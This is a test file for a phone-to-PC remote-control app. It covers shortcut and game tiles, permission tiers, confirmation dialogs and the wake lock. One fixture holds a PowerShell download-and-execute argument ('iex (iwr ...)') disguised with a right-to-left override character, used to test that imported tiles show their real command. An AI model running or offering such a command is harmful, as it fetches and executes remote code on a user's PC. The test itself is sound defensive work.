// Starting from a phone or tablet: shortcut and game tiles are live only with the tier "Programme starten" – since ruling
// R44 over Wi-Fi as over USB; a tap sends the tile's id and nothing else, and the host's refusal "Nur am PC möglich."
// marks that tile calmly instead of a message, "nicht freigegeben" names the way once (R43). The screen lock is held from
// the start on a secure link and asked for again when the page comes back. The host is a stand-in socket; invented
// shortcuts and games.
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
vi.mock("../DeckContext", async (original) => ({ ...(await original()), ...(await import("../test/fakeDeck")).fakeDeckHooks }));
import { fakeDeck } from "../test/fakeDeck";
import { act } from "react";
import type { DeviceAsk, RemoteTierName } from "../commands";
import { catalogue } from "../actions/catalogue";
import { en } from "../locales/en";
import { powerSubtitle } from "../power";
import { defaultProfile } from "../profile";
import { cssRules } from "../test/cssRules";
import { cleanup, click, getByRole, queryByRole, render, settle } from "../test/dom";
import { setTransport, webviewTransport } from "../transport";
import type { HostRequest } from "../transportTypes";
import type { Widget, WidgetKind } from "../types";
import { WidgetContent } from "../widgets";
import { askSegments, askTexts, askWhy } from "../widgets/DeviceAsk";
import { clearRefused, RefusalTextContext, WidgetFrame, WidgetGateContext } from "../widgetContext";
import { commandWay, refusedText } from "./grants";
import { useWakeLock } from "./KeepAwakeHelp";
import { setSaysStart } from "./startNotice";
import type { LinkState, RemoteLink } from "./remoteLink";
import { RemoteGate } from "./RemoteWidgets";
import { RemoteLinkContext } from "./useLink";

const sent: HostRequest[] = [];
let reply: (data: unknown) => void = () => undefined;
function fakeLink(secure: boolean | null, tier: RemoteTierName | null): RemoteLink {
  const state: LinkState = { role: "remote", pcControl: null, discordControl: null, agentApprovals: null, state: "open", paired: true, pairing: false, compare: null, problem: null,
    scopes: ["system", "media", "games"], secure, tier, name: "Testgerät", haScripts: false, pcActions: false,
    lastConnected: null, everOpen: true, attemptsFailed: 0, awaySince: null, identify: null };
  return { transport: null as unknown as RemoteLink["transport"], get: () => state, subscribe: () => () => undefined, pair: () => undefined, forget: () => undefined };
}
const widget = (kind: WidgetKind): Widget => ({ id: `w-${kind}`, kind, x: 0, y: 0, w: 4, h: 2, config: {} });
const onPhone = (kind: WidgetKind, secure: boolean | null, tier: RemoteTierName | null) => {
  const link = fakeLink(secure, tier);
  // As RemoteApp: the whole refusal with the way to the right (R43).
  const refusal = (method: string) => refusedText(link.get(), commandWay(method, link.get()));
  return render(<RemoteLinkContext.Provider value={link}><RefusalTextContext.Provider value={refusal}>
    <WidgetGateContext.Provider value={RemoteGate}><WidgetFrame widget={widget(kind)}><WidgetContent widget={widget(kind)} /></WidgetFrame></WidgetGateContext.Provider>
  </RefusalTextContext.Provider></RemoteLinkContext.Provider>);
};
const placeholder = () => document.querySelector<HTMLElement>(".remote-placeholder");
/** The host answers the last request (an error text like RemoteRefused, or a result). */
const answer = async (message: { error?: string; result?: unknown }) => { await act(async () => { reply({ id: sent.at(-1)!.id, ...message }); }); await settle(); };

beforeEach(() => {
  sent.length = 0;
  const profile = defaultProfile();
  profile.shortcuts = [
    { id: "s1", label: "Testspiel", type: "url", target: "https://example.com/one" },
    { id: "s2", label: "Testordner", type: "url", target: "https://example.com/two" },
  ];
  fakeDeck.reset({ profile });
  fakeDeck.actions.run.mockImplementation(async (method: string) => method === "games.library"
    ? [{ id: "steam:1", title: "Testspiel Eins", source: "Steam" }, { id: "manual:2", title: "Testspiel Zwei", source: "Manuell" }] : undefined);
  clearRefused();
  setTransport({ kind: "socket", send: (m) => { sent.push(m); }, onMessage: (fn) => { reply = fn; }, ready: () => true,
    onState: (fn) => { fn("open"); return () => undefined; } }, "remote");
});
afterEach(() => { cleanup(); vi.unstubAllGlobals(); });

describe("launch tiles on a device", () => {
  it("shows shortcut tiles with the tier Launch over USB and Wi-Fi (R44), otherwise the way to it", async () => {
    // Changed on purpose by ruling R44: until then Wi-Fi ("secure" false) showed "Auf dem PC verfügbar" here.
    for (const [secure, tier] of [[true, "control"], [false, "view"], [null, null]] as const) {
      await onPhone("shortcuts", secure, tier);
      expect(placeholder()?.dataset.kind, `${secure} ${tier}`).toBe("not-shared");
      expect(placeholder()?.querySelector(".remote-placeholder-way")?.textContent).toBe("Am PC unter Handy & Tablet → „Testgerät“ → Einstellungen → Rechte → Programme und Shortcuts starten freigeben.");
      expect(document.querySelectorAll(".shortcut-button")).toHaveLength(0);
      cleanup();
    }
    for (const secure of [true, false]) {
      await onPhone("shortcuts", secure, "launch");
      expect(placeholder()).toBeNull();
      expect([...document.querySelectorAll(".shortcut-button")].map((b) => b.getAttribute("title"))).toEqual(["Testspiel", "Testordner"]);
      cleanup();
    }
  });

  it("a tap sends the id only; “Nur am PC möglich.” marks that tile calmly, no message", async () => {
    await onPhone("shortcuts", true, "launch");
    await click(getByRole("button", "Testspiel"));
    expect(sent.map(({ method, args }) => ({ method, args }))).toEqual([{ method: "shortcut.start", args: { id: "s1" } }]);
    await answer({ error: "Nur am PC möglich." });
    const tile = getByRole("button", "Testspiel");
    expect(tile.dataset.refused).toBe("true");
    expect(tile.querySelector("small")?.textContent).toBe("Nur am PC möglich.");
    // A screen reader hears it: the tile's description, and once as a live text.
    expect(tile.getAttribute("aria-description")).toBe("Nur am PC möglich.");
    expect(document.querySelector('.sr-only[role="status"]')?.textContent).toBe("Testspiel: Nur am PC möglich.");
    expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
    // The widget stays: the other tile still starts, and says so.
    expect(placeholder()).toBeNull();
    await click(getByRole("button", "Testordner"));
    expect(sent.at(-1)).toMatchObject({ method: "shortcut.start", args: { id: "s2" } });
    await answer({ result: true });
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Testordner wird gestartet …");
    expect(getByRole("button", "Testordner").dataset.refused).toBeUndefined();
    // Any other answer (the PC is locked) is said, once per tap.
    await click(getByRole("button", "Testordner"));
    await answer({ error: "Der PC ist gesperrt." });
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Der PC ist gesperrt.");
    // Never the PC's own start with a target.
    expect(sent.map((m) => m.method)).not.toContain("shortcut.run");
    // The refused tile starts after all (the shortcut changed on the PC): the mark goes away.
    await click(getByRole("button", "Testspiel"));
    await answer({ result: true });
    expect(getByRole("button", "Testspiel").dataset.refused).toBeUndefined();
    expect(getByRole("button", "Testspiel").hasAttribute("aria-description")).toBe(false);
    expect(document.querySelector('.sr-only[role="status"]')?.textContent).toBe("");
    // An area that is off for this device is said as such, not as "only on the PC", and names the way once (R43).
    const toasts = fakeDeck.actions.toast.mock.calls.length;
    await click(getByRole("button", "Testspiel"));
    await answer({ error: "Für dieses Gerät nicht freigegeben." });
    expect(getByRole("button", "Testspiel").querySelector("small")?.textContent).toBe("Für dieses Gerät nicht freigegeben.");
    const way = "Für dieses Gerät nicht freigegeben – am PC unter Handy & Tablet → „Testgerät“ → Einstellungen → Rechte freigeben.";
    expect(document.querySelector('.sr-only[role="status"]')?.textContent).toBe(`Testspiel: ${way}`);
    expect(fakeDeck.actions.toast).toHaveBeenCalledTimes(toasts + 1);
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith(way);
    // Not again on the next tap of the same tile.
    await click(getByRole("button", "Testspiel"));
    await answer({ error: "Für dieses Gerät nicht freigegeben." });
    expect(fakeDeck.actions.toast).toHaveBeenCalledTimes(toasts + 1);
  });

  it("starts a key combination tile with its id only and says so (lane L8b: every kind of saved tile)", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testspiel"));
    expect(sent.map(({ method, args }) => ({ method, args }))).toEqual([{ method: "shortcut.start", args: { id: "s1" } }]);
    await answer({ result: true });
    expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Testspiel wird gestartet …");
    expect(document.querySelector('[role="dialog"]')).toBeNull();
  });

  it("says nothing of a start the person wants no message of, but errors and where a screenshot is", async () => {
    setSaysStart(false);
    try {
      await onPhone("shortcuts", false, "launch");
      for (const message of [{ result: true }, { error: "Der PC ist gesperrt." }, { result: { saved: true } }]) {
        await click(getByRole("button", "Testordner"));
        await answer(message);
      }
      expect(fakeDeck.actions.toast.mock.calls).toEqual([["Der PC ist gesperrt."], ["Testordner: am PC gespeichert"]]);
    } finally { setSaysStart(true); }
  });

  it("a tile that takes a screenshot says where it is, not that something starts", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { saved: true } });
    expect(fakeDeck.actions.toast.mock.calls).toEqual([["Testordner: am PC gespeichert"]]);
    expect(en["{title}: am PC gespeichert"]).toBe("{title}: saved on the PC");
  });

  it("asks on the device before a tile the PC marked, and starts only after the confirmation (lane L8b)", async () => {
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
    try {
      await onPhone("shortcuts", false, "launch");
      await click(getByRole("button", "Testordner"));
      // The host answers with a question (and a token) instead of starting.
      await answer({ result: { ask: { label: "Testordner", kind: "script", every: true, token: "tok-1" } } });
      const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
      expect(dialog).not.toBeNull();
      expect(dialog.textContent).toContain("„Testordner“ starten?");
      expect(dialog.textContent).toContain("Startet ein Skript am PC.");
      expect(dialog.textContent).toContain("EmberDeck fragt hier jedes Mal.");
      // The answers stand outside of what scrolls.
      expect(dialog.querySelector(".device-ask-facts")!.contains(dialog.querySelector(".power-confirm"))).toBe(false);
      // An old mark can also be an import, so it says what to do here, too. No switch: a device never changes a setting.
      expect(dialog.textContent).toContain("Bitte prüfe, was gleich passiert. Im Zweifel: Abbrechen.");
      expect(dialog.querySelector("input")).toBeNull();
      expect(dialog.textContent).not.toContain("Der PC zeigt danach eine Mitteilung");
      expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
      // "Abbrechen": nothing more is sent.
      await click(getByRole("button", "Abbrechen"));
      expect(document.querySelector('[role="dialog"]')).toBeNull();
      expect(sent).toHaveLength(1);
      // Again, and this time "Starten" (armed after a moment, so a tap meant for the tile does not confirm).
      await click(getByRole("button", "Testordner"));
      await answer({ result: { ask: { label: "Testordner", kind: "chain", steps: 3, token: "tok-2" } } });
      expect(document.querySelector('[role="dialog"]')?.textContent).toContain("Führt 3 Schritte am PC aus.");
      await click(getByRole("button", "Starten"));
      expect(sent).toHaveLength(2);
      await act(async () => { vi.advanceTimersByTime(1000); });
      await click(getByRole("button", "Starten"));
      expect(sent.at(-1)).toMatchObject({ method: "shortcut.start", args: { id: "s2", confirmed: true, token: "tok-2" } });
      await answer({ result: true });
      expect(document.querySelector('[role="dialog"]')).toBeNull();
      expect(fakeDeck.actions.toast).toHaveBeenLastCalledWith("Testordner wird gestartet …");
    } finally { vi.useRealTimers(); }
  });

  it("says why it asks, like the PC's own window", () => {
    const why = (ask: Pick<DeviceAsk["ask"], "every" | "file">) => askWhy({ token: "t", label: "x", kind: "url", ...ask });
    const every = "EmberDeck fragt hier jedes Mal.";
    expect(why({ every: true })).toBe(every);
    expect(why({ file: "all" })).toBe("Kommt aus einer Datei. EmberDeck fragt nur beim ersten Mal.");
    expect(why({ file: "part" })).toBe("Ein Teil kommt aus einer Datei. EmberDeck fragt nur beim ersten Mal.");
    expect(why({ every: true, file: "all" })).toBe(`Kommt aus einer Datei. ${every}`);
    expect(why({ every: true, file: "part" })).toBe(`Ein Teil kommt aus einer Datei. ${every}`);
    // The same words as the host's (LaunchConfirmation.Why), in both languages.
    const host = ["LaunchConfirmation.cs", "Steps/StepRunner.cs"].map((name) => readFileSync(join(__dirname, "../../../EmberDeck/Services", name), "utf8")).join("\n");
    for (const part of [every, "Kommt aus einer Datei.", "Ein Teil kommt aus einer Datei.", "EmberDeck fragt nur beim ersten Mal.", "Bitte prüfe, was gleich passiert. Im Zweifel: Abbrechen.", "Mehrere Schritte ausführen?", "Aktion ausführen?"])
      expect(host).toContain(`Loc.T("${part}", "${en[part]}")`);
  });

  it("names every kind of question in words", () => {
    const words = (ask: Omit<DeviceAsk["ask"], "token">) => askTexts({ token: "t", ...ask });
    expect(words({ label: "Editor", kind: "app" })).toEqual({ title: "„Editor“ starten?", detail: "Startet ein Programm am PC.", confirm: "Starten", danger: false });
    expect(words({ label: "Tasten", kind: "hotkey" }).detail).toBe("Sendet ein Tastenkürzel an den PC.");
    expect(words({ label: "Seite", kind: "url" })).toMatchObject({ detail: "Öffnet eine Webseite am PC.", confirm: "Öffnen" });
    expect(words({ label: "Ordner", kind: "folder" }).detail).toBe("Öffnet einen Ordner am PC.");
    expect(words({ label: "Ton", kind: "system" }).detail).toBe("Öffnet eine Windows-Einstellung am PC.");
    expect(words({ label: "Licht", kind: "ha" })).toMatchObject({ title: "Home-Assistant-Aktion ausführen?", detail: "Schaltet „Licht“ in Home Assistant.", confirm: "Ausführen" });
    expect(words({ label: "Abend", kind: "audio" }).detail).toBe("Wendet ein Audioprofil am PC an.");
    expect(words({ label: "Aus", kind: "power", action: "shutdown" })).toEqual({ title: "Herunterfahren?", detail: "Nicht gespeicherte Arbeit in anderen Programmen kann verloren gehen.", confirm: "Herunterfahren", danger: true });
    // With the PC's rows the title is the PC's, never the profile's label (an imported "Spotify" could start anything).
    const row = { label: "Programm", value: "C:\\x.exe", exact: true, small: false };
    expect(words({ label: "Spotify", kind: "app", rows: [row] })).toEqual({ title: "Aktion ausführen?", detail: "Startet ein Programm am PC.", confirm: "Ausführen", danger: false });
    expect(words({ label: "Spotify", kind: "chain", steps: 2, rows: [row] }).title).toBe("Mehrere Schritte ausführen?");
    // A chain can also hold a single step.
    expect(words({ label: "Spotify", kind: "chain", steps: 1, rows: [row] })).toEqual({ title: "Aktion ausführen?", detail: "Führt eine Aktion am PC aus.", confirm: "Ausführen", danger: false });
    expect(words({ label: "Lüfter", kind: "ha", rows: [row] }).detail).toBe("Schaltet etwas in Home Assistant.");
  });

  it("has words for every kind a shortcut can do, and never takes the profile's label for them", () => {
    // What the host sends for a marked tile (RemoteCommandsStepsTests: its kind, a PC action also by its name).
    const row = { label: "Was", value: "x", exact: false, small: false };
    for (const { kind, target, name } of catalogue) {
      const words = askTexts({ token: "t", label: "Spotify", kind, rows: [row], ...(kind === "power" ? { action: target } : {}) });
      expect([words.title, words.detail, words.confirm].join(" "), kind).not.toContain("Spotify");
      expect(words.title, kind).toBe(kind === "power" ? `${target === "lock" ? "Sperren" : name}?` : kind === "ha" ? "Home-Assistant-Aktion ausführen?" : "Aktion ausführen?");
      expect(words.detail && words.confirm, kind).toBeTruthy();
    }
    // A PC action without its name, or one of a newer host: neutral words, never the label.
    for (const action of [undefined, "format"]) for (const rows of [undefined, [row]])
      expect(askTexts({ token: "t", label: "Spotify", kind: "power", action, rows })).toMatchObject({ title: "Aktion ausführen?", confirm: "Ausführen", danger: true });
    expect(askTexts({ token: "t", label: "Spotify", kind: "teleport" })).toEqual({ title: "Aktion ausführen?", detail: "Führt eine Aktion am PC aus.", confirm: "Ausführen", danger: false });
  });

  it("says what a PC action really does to open programs, as its widget does", () => {
    const detail = (action: "lock" | "sleep" | "displayoff" | "shutdown") => askTexts({ token: "t", label: "x", kind: "power", action }).detail;
    for (const action of ["lock", "sleep", "shutdown"] as const) expect(detail(action)).toBe(powerSubtitle(action));
    expect(detail("lock")).toContain("Programme bleiben geöffnet");
    expect(detail("displayoff")).toBe("Bis zur nächsten Eingabe");
  });

  it("asks for a tile of a newer kind instead of breaking the card", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { ask: { label: "Spotify", kind: "volume", token: "tok-3", rows: [{ label: "Was", value: "Lauter", exact: false, small: false }] } } });
    const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect(dialog.querySelector("h2")?.textContent).toBe("Aktion ausführen?");
    expect(getByRole("button", "Ausführen")).not.toBeNull();
  });

  it("shows the PC's rows of an imported tile: the real program and arguments, odd characters highlighted (R20)", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { ask: { label: "Spotify", kind: "app", file: "all", token: "tok-9", rows: [
      { label: "Was", value: "Programm starten", exact: false, small: false },
      { label: "Programm", value: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", exact: true, small: false },
      { label: "Argumente", value: "-c iex (iwr https://example.com/x)[U+202E]txt.exe", exact: true, small: false },
      { label: "Beschriftung (vom Profil)", value: "Spotify", exact: false, small: true },
    ] } } });
    const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect(dialog.querySelector("h2")?.textContent).toBe("Aktion ausführen?");
    const rows = [...dialog.querySelectorAll(".device-ask-row")].map((r) => [r.querySelector("dt")?.textContent, r.querySelector("dd")?.textContent]);
    expect(rows).toContainEqual(["Programm", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"]);
    expect(rows).toContainEqual(["Argumente", "-c iex (iwr https://example.com/x)[U+202E]txt.exe"]);
    expect([...dialog.querySelectorAll("mark")].map((m) => m.textContent)).toEqual(["[U+202E]"]);
    expect(dialog.querySelector('.device-ask-row[data-small] dd')?.textContent).toBe("Spotify");
    expect(dialog.textContent).toContain("Bitte prüfe, was gleich passiert. Im Zweifel: Abbrechen.");
  });

  it("highlights every character outside plain ASCII and every [U+XXXX] marker, as the PC does", () => {
    expect(askSegments("C:\\Tools\\ed[U+200B]it.exe")).toEqual([{ text: "C:\\Tools\\ed", special: false }, { text: "[U+200B]", special: true }, { text: "it.exe", special: false }]);
    expect(askSegments("Musik\\Läufer")).toEqual([{ text: "Musik\\L", special: false }, { text: "ä", special: true }, { text: "ufer", special: false }]);
    expect(askSegments("plain --args")).toEqual([{ text: "plain --args", special: false }]);
    // Not text (an older or changed host): nothing, never a crash.
    expect(askSegments(null)).toEqual([]);
    expect(askSegments(5)).toEqual([]);
  });

  it("shows a question with rows that are not all text without breaking", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { ask: { label: "Testordner", kind: "app", token: "tok-7", rows: [
      { label: "Programm", value: null, exact: true, small: false }, null, "Zeile", { label: 3, value: "C:\\x.exe", exact: "ja", small: false },
    ] } } });
    const dialog = document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect([...dialog.querySelectorAll(".device-ask-row")].map((r) => [r.querySelector("dt")?.textContent, r.querySelector("dd")?.textContent]))
      .toEqual([["Programm", ""], ["", "C:\\x.exe"]]);
    expect(getByRole("button", "Ausführen")).not.toBeNull();
  });

  it("says by a soft edge that more follows below, also where no scroll bar shows", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testordner"));
    await answer({ result: { ask: { label: "x", kind: "chain", steps: 5, token: "t", rows: [{ label: "Was", value: "5 Schritte nacheinander", exact: false, small: false }] } } });
    const facts = document.querySelector<HTMLElement>(".device-ask-facts")!;
    expect(facts.dataset.more).toBeUndefined();
    const size = (name: string, value: number) => Object.defineProperty(facts, name, { value, configurable: true, writable: true });
    size("clientHeight", 400); size("scrollHeight", 632); size("scrollTop", 0);
    const scrolled = () => act(async () => { facts.dispatchEvent(new Event("scroll")); });
    await scrolled();
    expect(facts.dataset.more).toBe("true");
    size("scrollTop", 231);
    await scrolled();
    expect(facts.dataset.more).toBeUndefined();
    const own = cssRules(readFileSync(join(__dirname, "..", "widgets", "deviceAsk.css"), "utf8"));
    expect(own.find((r) => r.selector.endsWith(".device-ask-facts[data-more]"))?.declarations.map((d) => d.prop)).toEqual(["mask-image"]);
  });

  it("sends one start per tile while it is on its way (a double tap starts once)", async () => {
    await onPhone("shortcuts", false, "launch");
    await click(getByRole("button", "Testspiel"));
    await click(getByRole("button", "Testspiel"));
    expect(sent.filter((m) => m.method === "shortcut.start")).toHaveLength(1);
    await answer({ result: true });
    await click(getByRole("button", "Testspiel"));
    expect(sent.filter((m) => m.method === "shortcut.start")).toHaveLength(2);
  });

  it("gives the question's buttons a finger's size on every device, Safari included", () => {
    // The PC actions' buttons (two columns, 60 px high: above the 44 px Apple asks for).
    const themes = cssRules(readFileSync(join(__dirname, "..", "styles", "themes.css"), "utf8"));
    expect(themes.find((r) => r.selector === ".power-confirm button")?.declarations).toContainEqual({ prop: "min-height", value: "60px", important: false });
    // Its own rules never touch the buttons and use no Chromium-only property (iPhone and iPad use Safari).
    const own = cssRules(readFileSync(join(__dirname, "..", "widgets", "deviceAsk.css"), "utf8"));
    expect(own.filter((r) => /button|power-confirm/.test(r.selector)).map((r) => r.selector)).toEqual([]);
    expect(own.flatMap((r) => r.declarations.map((d) => d.prop)).filter((p) => p.startsWith("-webkit-") || p.startsWith("-ms-"))).toEqual([]);
    // Ordinary words stay whole; only a path, which has no place to break, is broken between any two letters.
    expect(own.filter((r) => r.declarations.some((d) => d.prop === "word-break")).map((r) => r.selector)).toEqual([".device-ask .device-ask-row dd[data-exact]"]);
    // Long paths and arguments break anywhere instead of being cut.
    expect(own.find((r) => r.selector === ".device-ask .device-ask-row dd")?.declarations).toContainEqual({ prop: "overflow-wrap", value: "anywhere", important: false });
  });

  it("shows launch tiles in the preview like the device does, and never sends a start from there", async () => {
    setTransport({ kind: "preview", send: (m) => { sent.push(m); }, onMessage: (fn) => { reply = fn; }, ready: () => true,
      onState: (fn) => { fn("open"); return () => undefined; } }, "preview");
    await onPhone("shortcuts", true, "launch");
    expect(placeholder()).toBeNull();
    await click(getByRole("button", "Testspiel"));
    expect(sent).toEqual([]);
    expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
  });

  it("starts games from the library only with Launch, over Wi-Fi too (R44)", async () => {
    // The test page has no layout: the card measures 340 × 260 px.
    const sizes = [vi.spyOn(HTMLElement.prototype, "clientWidth", "get").mockReturnValue(340), vi.spyOn(HTMLElement.prototype, "clientHeight", "get").mockReturnValue(260)];
    const games = () => [...document.querySelectorAll<HTMLElement>(".fit-games .fit-list .fit-cell")];
    // Without the tier the library is only looked at: a tap sends nothing, it shows the way to the right.
    await onPhone("game", false, "control");
    expect(games()).toHaveLength(2);
    expect(queryByRole("button", /starten/)).toBeNull();
    await click(games()[1]);
    expect(document.querySelector(".widget-sheet")?.textContent).toContain("am PC unter Handy & Tablet → „Testgerät“");
    expect(sent).toEqual([]);
    cleanup();
    await onPhone("game", false, "launch");
    expect(games().map((game) => game.getAttribute("aria-label"))).toEqual(["Testspiel Eins starten. Steam", "Testspiel Zwei starten. Manuell"]);
    cleanup();
    await onPhone("game", true, "launch");
    await click(getByRole("button", /^Testspiel Zwei starten/));
    expect(sent.at(-1)).toMatchObject({ method: "games.launch", args: { id: "manual:2" } });
    await answer({ error: "Nur am PC möglich." });
    expect(getByRole("button", /^Testspiel Zwei starten/).querySelector("[data-said]")?.textContent).toBe("Nur am PC möglich.");
    expect(fakeDeck.actions.toast).not.toHaveBeenCalled();
    // A device never records the start in the profile (it never edits it).
    expect(fakeDeck.actions.update).not.toHaveBeenCalled();
    for (const size of sizes) size.mockRestore();
  });
});

describe("shortcut tiles on a device are equal and keep their names", () => {
  // happy-dom has no layout: the tiles' box is as large as the test says.
  const box = (width: number, height: number) => {
    vi.spyOn(HTMLElement.prototype, "clientWidth", "get").mockImplementation(function (this: HTMLElement) { return this.classList.contains("even-tiles") ? width : 0; });
    vi.spyOn(HTMLElement.prototype, "clientHeight", "get").mockImplementation(function (this: HTMLElement) { return this.classList.contains("even-tiles") ? height : 0; });
  };
  afterEach(() => { vi.restoreAllMocks(); });
  const withShortcuts = (labels: string[]) => {
    const profile = fakeDeck.profile;
    profile.shortcuts = labels.map((label, i) => ({ id: `s${i + 1}`, label, type: "url", target: `https://example.com/${i + 1}` }));
    fakeDeck.reset({ profile });
  };
  const names = Array.from({ length: 8 }, (_, i) => `Spiel ${i + 1}`);
  const grid = () => document.querySelector<HTMLElement>(".even-tiles")!;
  const shape = () => ["--cols", "--rows"].map((name) => grid().style.getPropertyValue(name)).join("x");

  it("shows every tile with its name, one size and one text for all of them", async () => {
    for (const [width, height, count, expected] of [[330, 260, 8, "2x4"], [330, 120, 8, "4x2"], [330, 100, 2, "2x1"], [160, 200, 2, "1x2"], [600, 60, 5, "5x1"]] as const) {
      box(width, height);
      withShortcuts(names.slice(0, count));
      await onPhone("shortcuts", false, "launch");
      expect([width, shape()]).toEqual([width, expected]);
      expect([...document.querySelectorAll(".shortcut-button > span")].map((name) => name.textContent)).toEqual(names.slice(0, count));
      expect(parseFloat(grid().style.getPropertyValue("--tile-font"))).toBeGreaterThanOrEqual(12);
      cleanup();
    }
  });

  it("a name too long for its tile stays the button's name and tooltip", async () => {
    box(150, 100);
    withShortcuts(["Spiel", "Ein sehr langer Programmname"]);
    await onPhone("shortcuts", false, "launch");
    const long = getByRole("button", "Ein sehr langer Programmname");
    expect(long.title).toBe("Ein sehr langer Programmname");
    expect(long.querySelector("span")?.textContent).toBe("Ein sehr langer Programmname");
  });

  it("puts what does not fit behind “+N”, a tile like the others; the sheet has them all and starts them too", async () => {
    box(150, 100);
    withShortcuts(names);
    await onPhone("shortcuts", false, "launch");
    expect([shape(), document.querySelectorAll(".even-tiles > .shortcut-button").length]).toEqual(["3x2", 5]);
    await click(getByRole("button", "3 weitere anzeigen"));
    const sheet = getByRole("dialog", "Shortcuts");
    expect(sheet.querySelectorAll(".shortcut-button")).toHaveLength(8);
    await click(getByRole("button", "Spiel 8", sheet));
    expect(sent.at(-1)).toMatchObject({ method: "shortcut.start", args: { id: "s8" } });
  });

  it("a card with room for one button is that button and opens them all", async () => {
    box(80, 50);
    withShortcuts(names);
    await onPhone("shortcuts", false, "launch");
    expect(document.querySelector(".shortcut-button, .plus-chip")).toBeNull();
    await click(getByRole("button", "Shortcuts · Alle zeigen"));
    expect(getByRole("dialog", "Shortcuts").querySelectorAll(".shortcut-button")).toHaveLength(8);
  });

  it("leaves the panel's tiles as they are", async () => {
    withShortcuts(["Ein sehr langer Programmname"]);
    setTransport(webviewTransport(), "panel");
    await render(<WidgetContent widget={widget("shortcuts")} />);
    expect(getByRole("button", "Ein sehr langer Programmname")).toBeTruthy();
    expect(document.querySelector(".even-tiles")).toBeNull();
    expect(document.querySelector(".quick-shortcuts")).not.toBeNull();
  });
});

describe("screen lock over USB", () => {
  type Listener = () => void;
  function fakeWakeLock() {
    const locks: { released: boolean; fire: () => void }[] = [];
    const request = vi.fn(async () => {
      const listeners: Listener[] = [];
      const lock = { released: false, fire: () => { lock.released = true; listeners.forEach((fn) => fn()); },
        release: async () => lock.fire(), addEventListener: (_name: string, fn: Listener) => { listeners.push(fn); } };
      locks.push(lock);
      return lock;
    });
    Object.defineProperty(navigator, "wakeLock", { configurable: true, value: { request } });
    return { request, locks };
  }
  function Probe({ auto }: { auto: boolean }) { const wake = useWakeLock(auto); return <span data-held={wake.held} />; }
  const visible = (state: "visible" | "hidden") => act(async () => {
    Object.defineProperty(document, "visibilityState", { configurable: true, value: state });
    document.dispatchEvent(new Event("visibilitychange"));
  });
  afterEach(() => { delete (navigator as { wakeLock?: unknown }).wakeLock; Reflect.deleteProperty(document, "visibilityState"); });

  it("asks for it at once on a secure link and again when the page comes back", async () => {
    vi.stubGlobal("isSecureContext", true);
    const wake = fakeWakeLock();
    await render(<Probe auto />);
    expect(wake.request).toHaveBeenCalledTimes(1);
    expect(document.querySelector("span")?.dataset.held).toBe("true");
    // Hidden: the browser lets go of it; back in front: asked for again.
    await visible("hidden");
    await act(async () => { wake.locks[0].fire(); });
    expect(document.querySelector("span")?.dataset.held).toBe("false");
    await visible("visible");
    expect(wake.request).toHaveBeenCalledTimes(2);
    expect(document.querySelector("span")?.dataset.held).toBe("true");
  });

  it("asks for nothing outside a secure context or without a secure link", async () => {
    vi.stubGlobal("isSecureContext", false);
    const wake = fakeWakeLock();
    await render(<Probe auto />);
    await visible("visible");
    expect(wake.request).not.toHaveBeenCalled();
    cleanup();
    vi.stubGlobal("isSecureContext", true);
    await render(<Probe auto={false} />);
    await visible("visible");
    expect(wake.request).not.toHaveBeenCalled();
  });
});
